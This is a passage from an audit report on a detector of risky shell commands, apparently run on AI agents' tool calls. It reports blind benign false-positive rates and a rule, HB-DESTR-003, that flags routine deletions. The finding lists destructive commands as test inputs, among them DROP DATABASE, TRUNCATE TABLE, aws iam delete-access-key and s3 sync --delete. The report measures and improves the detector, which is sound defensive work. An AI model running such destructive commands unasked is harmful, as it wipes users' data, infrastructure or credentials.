**Verifier evidence.** Re-ran repro_04: frozen corpus checksums OK, rules hash d3c2ecd19907; blind alert 1/40 = 2.5% [0.4, 12.9], finding 13/40 = 32.5% [20.1, 48.0], signal 12/40, against published 0/87, 5/87, 14/87. Recomputed independently: Fisher p = 0.00015 (finding), 0.315 (alert), 0.0968 (signal); per event 14/105 against 5/97, p = 0.0552. The "31 of 102 finding/alert rules never fired or expected" count reproduces from the committed scenarios.json. Hook path as uid 1000 with defaults: alert in 1, finding in 12 of 34. The scenarios read as ordinary work. The limit is already stated: bench/results/scenarios.md:11-12 ("not blind"; benign look-alikes "bound the false-positive rate only on this hand-picked set"), bench/results/scenarios-notes.md:162 ("no blind or time-split held-out set"), docs/LIMITATIONS.md:102-103, docs/RULES.md:27. README.md:160 states the 0/5/14 figures correctly as a measurement. The size of the gap and the untried rules are not stated. The scenario-level gap is partly length (2.6 against 1.1 events); per event it is not significant at 5%.

**Root cause (verifier).** bench/scenarios/benign-lookalikes.yaml was written by the rules' author, mostly one event per scenario, and leaves 31 finding/alert rules with no scenario trial. This is a measurement limit that the docs state, not a code defect.

**Fix guidance (verifier).** Document and extend; no code defect. Add the 40 frozen scenarios (or their classes) to bench/scenarios as a separately labelled independent benign set and report both sets. In README.md:160 and docs/LIMITATIONS.md:102 add the blind figures (1/40 alert, 13/40 finding, 14/105 events) and say the benign rates on the project's own set are a lower bound. In the report, print the number of finding/alert rules with no scenario trial beside the benign rates. Do not claim the blind rate falls to 11/40 until the three precision fixes are redone safely.

**Final status at 8c335fe: documented only.** Final documentation pass: the blind benign set was run again with the final rules and published in bench/results/blind-benign.md (release rules 1 alert, 13 findings, 12 signals in 40; final rules 0, 12, 12), and the README gives it next to the scenario benchmark. The 40 scenarios were not added to bench/scenarios, and no per-event rate is published.

### blind-5: HB-DESTR-003 raises a high finding 'Infrastructure or data store destroyed' on deploys, key rotation and test-database resets

Severity: low. Verdict: disclosed. Fix status: documented only.

**Claim.** internal/rules/packs/destructive.yaml:276-294 (HB-DESTR-003, finding, high, confidence high); its falsepositives line (294) names only "Tearing down a sandbox stack". The published corpus shows it on 1 of 87 benign scenarios (terraform-destroy-sandbox).

**Experiment.** Three blind benign scenarios (site deploy, access key rotation, test database reset) through benchrun and the real hook path; then seven single commands through `hawkbell detect` of the release binary.

**Result.** HB-DESTR-003 finding high on 7 of 7: `aws s3 sync ./dist s3://bucket --delete`, `aws iam delete-access-key` (rotation), `aws ecr batch-delete-image` of a PR tag, `aws logs delete-log-group` of a scratch group, `DROP DATABASE IF EXISTS app_test` on localhost, `dropdb --if-exists app_test`, `TRUNCATE TABLE sessions` on a local test database. On the blind set this one rule accounts for 3 of the 13 finding scenarios (3/40 against 1/87 published).

**Root cause.** internal/shellx/sem_dev.go:496-499 labels every aws operation starting with delete-, terminate-, destroy-, deregister- or batch-delete- as cloud_delete, and :431 labels s3 sync --delete the same; destructive.yaml:299 gives every value of shell.destructive one rule at severity high.

**Proposed fix (reviewer).** Split the fact: keep cloud_delete for operations that remove infrastructure or stored data (terminate-instances, delete-db-instance, delete-bucket, s3 rb, delete-stack ...) and give credential, image-tag, log-group and sync --delete operations a separate value matched at medium or signal class; score db_drop and db_truncate lower when the client targets localhost or a loopback address. List these cases in the rule's falsepositives and add them as benign look-alikes.

**Verdict.** disclosed

**Verifier evidence.** Re-ran repro_05 with the release binary: HB-DESTR-003 finding/high on 7 of 7 (`aws s3 sync --delete`, `aws iam delete-access-key`, `aws ecr batch-delete-image`, `aws logs delete-log-group`, `DROP DATABASE IF EXISTS app_test` on localhost, `dropdb --if-exists`, `TRUNCATE TABLE` on localhost). It accounts for 3 of the 13 blind finding scenarios; the published corpus shows it on 1/87 benign. This is the documented scope: internal/rules/packs/destructive.yaml:278-281 ("terraform destroy, cloud CLI deletes and terminations, kubectl delete namespace, or DROP DATABASE"), with a reference at :291 to the Amazon Q wiper's `iam delete-user`; docs/RULES.md:27 (finding: "Worth a look; may be legitimate. Broad rules are findings or signals"); docs/LIMITATIONS.md:10 (whether the user asked for a deletion needs a judge). Gaps in the wording only: TRUNCATE is matched (destructive.yaml:298) but not in the description; the falsepositives line (:294) names only sandbox teardown; `confidence: high` is generous for a credential or image-tag deletion. 0 hits in the 13,864-call release replay.

**Root cause (verifier).** internal/shellx/sem_dev.go:496-499 labels every aws operation starting with delete-, terminate-, destroy-, deregister- or batch-delete- (and purge-queue) as cloud_delete, and :431 does the same for `s3 sync --delete`; destructive.yaml:298 maps all of cloud_delete, db_drop and db_truncate to one high finding. This is broad by design and described as such.

**Fix guidance (verifier).** Document first: add TRUNCATE to the description and list key rotation, image-tag and log-group deletion, `s3 sync --delete` deploys and local test-database resets under falsepositives; add them as benign look-alikes so the benign rate reflects them. Tiering is optional. If done, never drop the fact: keep cloud_delete for infrastructure and stored data, add a second value for credential and tag deletions matched at medium, and lower severity only when the database client names a loopback host explicitly. A missing -h must not count as local, and no branch may go silent. Pin with inline tests for each tier and keep `aws ec2 terminate-instances` and `terraform destroy` as match tests.

**Repair (F1c, documented only).** Pack text first, as assigned. The HB-DESTR-003 description names TRUNCATE and states how broad the rule is: every aws delete-*, terminate-*, destroy-*, deregister-* and batch-delete-* call, s3 sync --delete, and DROP or TRUNCATE against any database, a local test database included. Four false-positive cases are listed (access-key rotation, image tag or log group deletion, a deploy with s3 sync --delete, a local test database reset). Six inline tests pin today's behaviour so a later tiering has a baseline. No tiering was done and no fact was dropped.

**Left open.** The seven routine commands still raise a high finding each. Tiering (a lower class or severity for local databases, key rotation and sync deploys) needs a decision on which destructive facts are routine; the rule keeps confidence as it was.
